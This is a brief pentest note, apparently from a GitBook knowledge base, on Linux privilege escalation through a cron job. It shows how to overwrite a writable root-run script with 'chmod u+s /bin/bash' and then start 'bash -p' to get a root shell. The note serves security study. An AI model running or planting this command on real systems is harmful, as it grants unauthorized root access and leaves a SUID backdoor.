---
icon: clock
---

# Cron Jobs - Modified Script (Bash) - Linux Privilege Escalation

In this case, we find that a script.sh ** is running**:

<figure><img src="../../.gitbook/assets/Pasted image 20231121233702.png" alt="" width="563"><figcaption></figcaption></figure>

What we will do is **modify** the script with the following content:

```bash
sleep 2
chmod u+s /bin/bash
```

We run a Bash with the **p** privilege parameter:

<figure><img src="../../.gitbook/assets/Pasted image 20231121234424.png" alt=""><figcaption></figcaption></figure>
